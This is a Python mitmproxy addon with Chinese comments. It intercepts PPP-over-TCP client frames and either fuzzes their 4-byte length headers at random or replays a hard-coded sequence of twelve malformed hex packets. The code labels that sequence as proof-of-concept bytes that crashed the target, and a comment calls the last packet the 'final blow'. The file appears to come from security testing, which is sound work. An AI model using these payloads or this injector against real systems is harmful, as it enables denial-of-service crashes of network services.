from mitmproxy import tcp
from mitmproxy import ctx
import struct
import random
import datetime

class PPPCrashFuzzer:
    def __init__(self):
        self.log_file_path = "/home/user/Downloads/serial_log.txt"
        
        # ================= 配置区域 =================
        # 【序列重放模式】
        # 已根据截图识别并填入当时的完整发包序列
        self.replay_sequence = [
            # [15:07:43] Origin: 45 -> Modified: 13 (0x0d)
            "0000000d7eff7d23c0217d217d217d207d347d217d247d257d207d227d267d207d207d207d257d26fcbcd73ba82b7e",
            
            # [15:07:46] Origin: 38 -> Modified: 12 (0x0c)
            "0000000c7eff7d23c0217d227d227d207d307d227d267d207d207d207d207d257d269dcab57d3c90577e",
            
            # [15:07:46] Origin: 45 -> Modified: 2 (0x02) - 极短包
            "000000027eff7d23c0217d217d217d207d347d217d247d257d207d227d267d207d207d207d207d257d26fcbcd73ba82b7e",
            
            # [15:07:47] Origin: 39 -> Modified: 14 (0x0e)
            "0000000e7eff7d23c0217d217d217d207d347d217d247d257d207d227d267d207d207d207d257d269dcab57d3cba7d3f7e",
            
            # [15:07:49] Origin: 45 -> Modified: 24 (0x18)
            "000000187eff7d23c0217d217d217d207d347d217d247d257d207d227d267d207d207d207d207d257d26fcbcd73ba82b7e",
            
            # [15:07:52] Origin: 45 -> Modified: 28 (0x1c)
            "0000001c7eff7d23c0217d217d217d207d347d217d247d257d207d227d267d207d207d207d207d257d26fcbcd73ba82b7e",
            
            # [15:07:55] Origin: 45 -> Modified: 41 (0x29)
            "000000297eff7d23c0217d217d217d207d347d217d247d257d207d227d267d207d207d207d207d257d26fcbcd73ba82b7e",
            
            # [15:07:58] Origin: 45 -> Modified: 12 (0x0c)
            "0000000c7eff7d23c0217d217d217d207d347d217d247d257d207d227d267d207d207d207d207d257d26fcbcd73ba82b7e",
            
            # [15:08:01] Origin: 45 -> Modified: 35 (0x23)
            "000000237eff7d23c0217d217d217d207d347d217d247d257d207d227d267d207d207d207d207d257d26fcbcd73ba82b7e",
            
            # [15:08:04] Origin: 45 -> Modified: 36 (0x24)
            "000000247eff7d23c0217d217d217d207d347d217d247d257d207d227d267d207d207d207d207d257d26fcbcd73ba82b7e",
            
            # [15:08:07] Origin: 45 -> Modified: 44 (0x2c)
            "0000002c7eff7d23c0217d217d217d207d347d217d247d257d207d227d267d207d207d207d207d257d26fcbcd73ba82b7e",
            
            # [15:08:10] Origin: 45 -> Modified: 14 (0x0e) - 最后一击
            "0000000e7eff7d23c0217d217d217d207d347d217d247d257d207d227d267d207d207d207d207d257d26fcbcd73ba82b7e"
        ]
        
        self.packet_count = 0
        # ===========================================

    def log_event(self, info_str):
        current_time = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        log_message = f"[{current_time}] {info_str}"
        ctx.log.warn(log_message)
        try:
            with open(self.log_file_path, "a", encoding="utf-8") as f:
                f.write(log_message + "\n")
        except Exception:
            pass

    def tcp_message(self, flow: tcp.TCPFlow):
        message = flow.messages[-1]
        
        if not message.from_client:
            return

        content = message.content
        
        if len(content) < 5:
            return

        # 匹配 PPP 帧特征
        if content[:3] == b'\x00\x00\x00' and content[-1] == 0x7e:
            
            # === 模式判断 ===
            if len(self.replay_sequence) > 0:
                self.run_sequence_mode(flow, message)
            else:
                self.run_fuzz_mode(flow, message, content)

    def run_sequence_mode(self, flow, message):
        """序列重放模式：按顺序发送定义好的包"""
        if self.packet_count < len(self.replay_sequence):
            target_hex = self.replay_sequence[self.packet_count]
            
            try:
                poc_bytes = bytes.fromhex(target_hex)
                message.content = poc_bytes
                
                # 获取修改后(即PoC)的完整Hex用于日志确认
                actual_payload_hex = message.content.hex()

                info_str = f"[Sequence Replay] Step {self.packet_count + 1}/{len(self.replay_sequence)} | Full Payload: {actual_payload_hex}"
                
                flow.metadata["fuzzed"] = True
                flow.metadata["fuzzed_info"] = info_str
                self.log_event(info_str)
                
                # 计数器加一，准备发下一个
                self.packet_count += 1
                
            except ValueError:
                ctx.log.error("Invalid Hex String in sequence list!")
        else:
            # 列表发完了，如果还没崩，选择通过，或者可以记录一条日志
            # ctx.log.info("[Sequence Replay] Sequence finished. Passing through original packet.")
            pass

    def run_fuzz_mode(self, flow, message, content):
        """原本的随机 Fuzz 逻辑"""
        try:
            original_val = struct.unpack(">I", content[:4])[0]
        except struct.error:
            return

        if original_val > 1:
            decrement = random.randint(1, original_val - 1)
            new_val = original_val - decrement
            
            new_header = struct.pack(">I", new_val)
            message.content = new_header + content[4:]
            
            modified_content_hex = message.content.hex()

            info_str = (
                f"[Fuzz Random] Origin: {original_val} (0x{original_val:02x}) -> "
                f"Modified: {new_val} (0x{new_val:02x}) | "
                f"Full Payload: {modified_content_hex}"
            )

            flow.metadata["fuzzed"] = True
            flow.metadata["fuzzed_info"] = info_str
            self.log_event(info_str)
            
addons = [
    PPPCrashFuzzer()
]